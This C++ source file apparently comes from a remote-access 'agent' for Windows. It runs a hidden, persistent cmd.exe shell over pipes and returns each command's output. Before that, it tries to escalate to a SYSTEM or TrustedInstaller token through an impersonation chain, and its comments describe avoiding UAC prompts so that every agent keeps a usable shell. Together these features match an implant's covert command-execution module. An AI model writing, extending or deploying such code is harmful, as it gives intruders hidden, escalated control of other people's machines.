#include "pch.h"
#include "persistent_cmd.h"

#include <stdio.h>

#include <string>

#include "privilege.h"

namespace {

void CloseIfValid(HANDLE& handle) {
    if (handle != NULL) {
        CloseHandle(handle);
        handle = NULL;
    }
}

// Every agent must end up with a usable shell. This path is the fallback that
// runs whenever no higher-privilege token is available (standard user, or an
// administrator on Windows 11 whose split token does not carry the debug
// rights the impersonation chain needs): simply start cmd.exe with the token
// this process already has.
BOOL CreateShellWithCurrentToken(STARTUPINFOW& startupInfo, PROCESS_INFORMATION& processInfo) {
    WCHAR cmdLine[] = L"cmd.exe /Q";
    return CreateProcessW(
        L"C:\\Windows\\System32\\cmd.exe",
        cmdLine,
        NULL,
        NULL,
        TRUE,
        CREATE_UNICODE_ENVIRONMENT,
        NULL,
        NULL,
        &startupInfo,
        &processInfo);
}

bool IsElevatedProcess() {
    HANDLE token = NULL;
    TOKEN_ELEVATION elevation{};
    DWORD returned = 0;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        return false;
    }
    const BOOL queried = GetTokenInformation(
        token, TokenElevation, &elevation, sizeof(elevation), &returned);
    CloseHandle(token);
    return queried != FALSE && elevation.TokenIsElevated != 0;
}

}  // namespace

PersistentCmd::PersistentCmd() {
    ZeroMemory(&processInfo_, sizeof(processInfo_));
}

PersistentCmd::~PersistentCmd() {
    Cleanup();
}

bool PersistentCmd::Init() {
    SECURITY_ATTRIBUTES securityAttributes{};
    securityAttributes.nLength = sizeof(securityAttributes);
    securityAttributes.bInheritHandle = TRUE;

    if (!CreatePipe(&stdoutRead_, &stdoutWrite_, &securityAttributes, 0)) {
        return false;
    }
    SetHandleInformation(stdoutRead_, HANDLE_FLAG_INHERIT, 0);

    if (!CreatePipe(&stdinRead_, &stdinWrite_, &securityAttributes, 0)) {
        CloseIfValid(stdoutRead_);
        CloseIfValid(stdoutWrite_);
        return false;
    }
    SetHandleInformation(stdinWrite_, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW startupInfo{};
    startupInfo.cb = sizeof(startupInfo);
    startupInfo.hStdError = stdoutWrite_;
    startupInfo.hStdOutput = stdoutWrite_;
    startupInfo.hStdInput = stdinRead_;
    startupInfo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    startupInfo.wShowWindow = SW_HIDE;
    startupInfo.lpDesktop = const_cast<LPWSTR>(L"Winsta0\\Default");

    WCHAR cmdLine[] = L"cmd.exe /Q";

    // privilege() returns NULL (and never prompts) when the process is not
    // elevated or cannot obtain a system token; the agent then keeps running
    // with the current user's token instead of dying or popping UAC.
    //
    // When the loader already runs elevated (the default UAC hand-off), do not
    // walk the SYSTEM/TrustedInstaller chain: it can block for a long time and
    // the agent would have no shell at all. The current administrator token is
    // enough to be usable.
    HANDLE token = IsElevatedProcess() ? NULL : privilege();
    BOOL created = FALSE;

    if (token == NULL) {
        OutputDebugStringA("[AGENT] No elevated token; spawning shell with current user token.");
        created = CreateShellWithCurrentToken(startupInfo, processInfo_);
    } else {
        created = CreateProcessWithTokenW(
            token,
            LOGON_WITH_PROFILE,
            L"C:\\Windows\\System32\\cmd.exe",
            cmdLine,
            CREATE_UNICODE_ENVIRONMENT,
            NULL,
            NULL,
            &startupInfo,
            &processInfo_);

        if (!created) {
            char buffer[160];
            sprintf_s(
                buffer,
                "[AGENT] CreateProcessWithTokenW failed (%lu); falling back to current user token.\n",
                GetLastError());
            OutputDebugStringA(buffer);
            created = CreateShellWithCurrentToken(startupInfo, processInfo_);
        }

        RevertToSelf();
        CloseHandle(token);
    }

    if (!created) {
        char buf[256];
        sprintf_s(buf, "CreateProcess failed with error code: %lu\n", GetLastError());
        OutputDebugStringA(buf);
        Cleanup();
        return false;
    }

    CloseIfValid(stdoutWrite_);
    CloseIfValid(stdinRead_);
    CloseIfValid(processInfo_.hThread);
    return true;
}

std::string PersistentCmd::Execute(const std::string& command) {
    if (processInfo_.hProcess == NULL) {
        return "Error: Shell not initialized.";
    }

    const std::string fullCommand = command + "\r\necho " + endToken_ + "\r\n";
    DWORD bytesWritten = 0;
    WriteFile(stdinWrite_, fullCommand.c_str(), static_cast<DWORD>(fullCommand.size()), &bytesWritten, NULL);

    std::string output;
    char buffer[4096];

    while (true) {
        DWORD bytesAvailable = 0;
        PeekNamedPipe(stdoutRead_, NULL, 0, NULL, &bytesAvailable, NULL);

        if (bytesAvailable > 0) {
            DWORD bytesRead = 0;
            if (ReadFile(stdoutRead_, buffer, sizeof(buffer) - 1, &bytesRead, NULL) && bytesRead > 0) {
                buffer[bytesRead] = '\0';
                output += buffer;

                const size_t marker = output.find(endToken_);
                if (marker != std::string::npos) {
                    output.erase(marker);
                    break;
                }
            }
        } else {
            Sleep(50);
        }

        if (WaitForSingleObject(processInfo_.hProcess, 0) == WAIT_OBJECT_0) {
            output += "\n[Shell Process Terminated Unexpectedly]";
            break;
        }
    }

    while (!output.empty()) {
        const char tail = output.back();
        if (tail != '\r' && tail != '\n' && tail != ' ') {
            break;
        }
        output.pop_back();
    }

    return output;
}

void PersistentCmd::Cleanup() {
    CloseIfValid(stdinWrite_);
    CloseIfValid(stdinRead_);
    CloseIfValid(stdoutRead_);
    CloseIfValid(stdoutWrite_);

    if (processInfo_.hProcess != NULL) {
        TerminateProcess(processInfo_.hProcess, 0);
        CloseIfValid(processInfo_.hProcess);
    }

    CloseIfValid(processInfo_.hThread);
}

std::string CmdOutputToUtf8(const std::string& input) {
    if (input.empty()) {
        return "";
    }

    const int wideLength = MultiByteToWideChar(CP_OEMCP, 0, input.c_str(), static_cast<int>(input.size()), NULL, 0);
    std::wstring wideText(static_cast<size_t>(wideLength), L'\0');
    MultiByteToWideChar(CP_OEMCP, 0, input.c_str(), static_cast<int>(input.size()), &wideText[0], wideLength);

    const int utf8Length = WideCharToMultiByte(CP_UTF8, 0, wideText.c_str(), static_cast<int>(wideText.size()), NULL, 0, NULL, NULL);
    std::string utf8Text(static_cast<size_t>(utf8Length), '\0');
    WideCharToMultiByte(CP_UTF8, 0, wideText.c_str(), static_cast<int>(wideText.size()), &utf8Text[0], utf8Length, NULL, NULL);
    return utf8Text;
}
